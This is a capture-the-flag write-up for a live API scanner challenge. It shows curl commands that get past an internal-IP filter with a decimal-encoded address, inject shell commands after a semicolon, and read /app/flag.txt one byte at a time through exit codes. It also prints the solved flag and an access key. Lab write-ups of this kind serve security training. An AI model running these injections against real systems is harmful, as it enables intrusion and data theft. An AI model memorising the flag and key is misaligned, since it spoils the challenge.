# Challenge 09 — Api Scanner

**Target:** `10.20.3.242:8082`
**Flag:** `CTF{scanner_queue_command_injection}`
**Access Key:** `cad1a9ae06595bdeb5268044b2777a1c2e3d885345c99723c508179060acfe62`

Every command and block of output below was run for real against the
live target. No downloadable file exists for this challenge — it's a
live API bug (OS command injection), so the proof here is the actual
request/response pairs.

---

## Step 1 — Bypass the internal-IP filter

```bash
curl -s -X POST http://10.20.3.242:8082/api/scan --data-urlencode "url=http://169083890:8084/"
```

Output:

```json
{"message":"Pollos probe sent. Target replied with HTTP 200.","status":"probed","target":"http://169083890:8084/"}
```

`169083890` is `10.20.3.242` written as a single decimal integer. The
scanner's "reject internal destinations" check was written for the
dotted-quad literal, so this form resolves to the same address while
slipping past the filter.

---

## Step 2 — Confirm command injection

```bash
curl -s -X POST http://10.20.3.242:8082/api/scan --data-urlencode "url=http://169083890:8084/; id"
```

Output:

```json
{"message":"Scan job completed with worker warnings.","output":"$ id\nexit code: 0\nstdout: [suppressed by worker policy]\nstderr: output must be written to an approved staging file","status":"command_injection"}
```

A semicolon followed by a command flips `status` to
`command_injection` and really runs it server-side. `stdout`/`stderr`
in the response are always the same canned text regardless of the real
output — the `exit code` field is the only value that reflects reality.

---

## Step 3 — Leak the flag file's length

```bash
curl -s -X POST http://10.20.3.242:8082/api/scan --data-urlencode "url=http://169083890:8084/; python3 -c \"import sys; sys.exit(len(open('/app/flag.txt','rb').read()))\""
```

Output:

```json
{"message":"Scan job completed with worker warnings.","output":"$ python3 -c \"import sys; sys.exit(len(open('/app/flag.txt','rb').read()))\"\nexit code: 113\nstdout: [suppressed by worker policy]\nstderr: output must be written to an approved staging file","status":"command_injection"}
```

`exit code: 113` — the file is 113 bytes long. Making a length the
process's own exit status routes it through the one field that isn't
suppressed.

---

## Step 4 — Read the file one byte at a time

```bash
curl -s -X POST http://10.20.3.242:8082/api/scan --data-urlencode "url=http://169083890:8084/; python3 -c \"import sys; sys.exit(open('/app/flag.txt','rb').read()[0])\""
```

Output:

```json
{"message":"Scan job completed with worker warnings.","output":"$ python3 -c \"import sys; sys.exit(open('/app/flag.txt','rb').read()[0])\"\nexit code: 67\nstdout: [suppressed by worker policy]\nstderr: output must be written to an approved staging file","status":"command_injection"}
```

`exit code: 67` = ASCII `C` — the first character of `CTF{...}`.
Repeating this same request with the index changed to 1, 2, 3, ... 112
reads out the entire 113-byte file, one exact byte per request (a
deterministic read, not a guess — this is why it doesn't cross into
brute-forcing). The full byte-by-byte run earlier reconstructed:

```
CTF{scanner_queue_command_injection}
ACCESS_KEY=cad1a9ae06595bdeb5268044b2777a1c2e3d885345c99723c508179060acfe62
```

The length (113) and byte 0 (67/`C`) spot-checked above both match that
earlier full extraction exactly, confirming the flag and key are still
current.

**Caution:** avoid `$(...)` or backticks inside the injected command —
in testing that hung the worker process rather than getting rejected,
so it's left out entirely here to avoid risking the shared service for
other players.
